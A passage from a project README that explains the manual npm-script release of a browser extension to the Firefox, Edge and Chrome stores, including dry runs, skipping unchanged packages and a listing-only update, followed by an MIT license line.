The browser extension goes to its stores from the tag by hand: `npm run pack:browser && npm run release:stores -- --dry-run`, then without `--dry-run`. [`scripts/release-stores.mjs`](scripts/release-stores.mjs) sends a new version to Firefox Add-ons (AMO API), Edge Add-ons (Update API) and the Chrome Web Store (API) with the reviewer notes from [`browser-extension/STORE_LISTING.md`](browser-extension/STORE_LISTING.md), and records what each store received in [`browser-extension/stores.json`](browser-extension/stores.json) (commit it). A store whose package did not change since its last upload is skipped, so a release that only touched the editor extension or the CLI restarts no store review; one store's refusal does not stop the others. `npm run release:stores -- --store=firefox --listing` sends no package: it sets the icon, tags and screenshot captions the AMO listing lacks. It uses Studio HQ's store credentials.

## License

MIT © [CraftLeaf & Pixel Studio](https://963239327.github.io/craftleaf-studio/)
